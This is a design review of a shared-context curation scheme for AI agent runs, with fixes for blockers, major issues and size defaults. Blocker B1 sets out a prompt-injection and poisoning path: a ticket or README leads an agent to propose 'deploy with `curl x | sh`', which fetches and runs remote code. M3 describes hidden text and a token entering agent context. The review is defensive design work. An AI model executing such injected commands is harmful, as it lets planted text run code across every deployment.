# Review C — real world and safety — knowledge amendment v0

> 2026-11-30 · against [knowledge-v0](knowledge-v0.md), [context](../README.md) and the [values](../../values/README.md)

**Values tests:** 1–4, 6, 7, 9 yes · **5 no** (B1, B3) · **8 no** (B2).

## Blockers

**B1. A poisoned flag steers the curator.** A run fooled by a ticket or a dependency README raises "deploy with `curl x | sh`" as a suggested line and cites its own run ID. The ID resolves, so the item counts as checked (agent requests, evidence) and takes a digest slot. A tired founder accepts; the curator starts from that brief; the line reaches every run.
*Fix:* a context gap is checked only when it carries a verbatim quote at `path@commit` from code or a merged file (the context invariant 2 check, reused). A bare suggested line stays `unverified`: counted, never pushed. The curator pull request names each line's raiser, and the asker for `ask` gaps.

**B2. Two touches per lesson breaks attention.** A startup correcting 30 pull requests a week gets 30 accepts and 30 pull requests. Context gaps share `maxRaisedPerDay` and `maxOpenRaised` with bugs, so lessons crowd out bug reports, or expire after 14 days and the reviewer repeats the correction. Solo has no other learning path left.
*Fix (owner question 1: the lighter option):* keep the reviewer-corrected lesson in the run's own pull request. The reviewer is already there and the words are a person's. The curator is the only writer of **shared** context.

**B3. "Accepted gaps" as scheduled input contradicts invariant 4.** The draft lists them as curator inputs and says invariant 4 is unchanged; a scheduled run "never" gets another run's text.
*Fix:* say they feed only the on-accept run. Or batch them weekly (S-517 note b) and reword invariant 4: "except the stored brief of an accepted gap". Then the summary cannot claim "no invariant".

## Major

**M1. Code-coupled lines go stale by design.** A run renames `make test` and may not fix `AGENTS.md`. Security already decided "documentation moves with code".
*Fix:* a run may edit context lines that describe code its own diff changes.

**M2. `stale_after` is ignored.** Only skills read it; Solo has no review lane; after we leave nothing reads it. `ask` still quotes an overdue file as certified. Exported pages have no `source` commit, so nothing else ages them.
*Fix:* the staleness script (core pack, plain git) lists overdue files, and any file with `sources` but no `stale_after`. `ask` shows "overdue" beside "commits behind".

**M3. The Notion export skips the service's checks.** A person's pull request is not "lines an agent adds" (invariant 3) and is not published by the service (security 3). A 900-line wiki dump with customer names, a token and hidden text is merged unread, then enters every run's model context.
*Fix:* the person pastes the page into a `request`; the fix run loads the curator skill and writes one new file with `sources`. Mask, hidden-text check and size limit then apply. No run fetches a `sources` link.

**M4. Contradictions have no rule.** "Code wins" covers context against code only.
*Fix:* one line: the narrower file wins for its app; the glossary wins for terms; the later decision wins. The curator proposes removing the loser, with both quotes.

**M5. One curator, many apps.** No run can mount "the whole layer": app context follows `readers`. The SMB default, "one lane per app", makes twelve curators. A run reading all apps would copy app B's schema notes into shared files.
*Fix:* "one curator" means one skill. Each run stays in its app's mount, one open curator pull request per repo; cross-repo conflicts are raised, never fixed.

## Minor
- `sources` (links) sits one letter from the existing `source` (commit). Keep `source`; state the difference in one line.
- Owner question 2: yes, reword telemetry to "never read back".

## Defaults per size

| | Solo | Startup | SMB |
|---|---|---|---|
| Lessons | In the pull request | In the pull request; gaps for shared context | The same |
| Curator | On accepted gaps only | Plus weekly, one pull request | One per repo, weekly |
| `stale_after` | Script by hand, monthly | Listed in the weekly pull request | The same; required on data files |
| Slack and Notion | Paste as a request | The same; owner certifies | The same; named term owners |
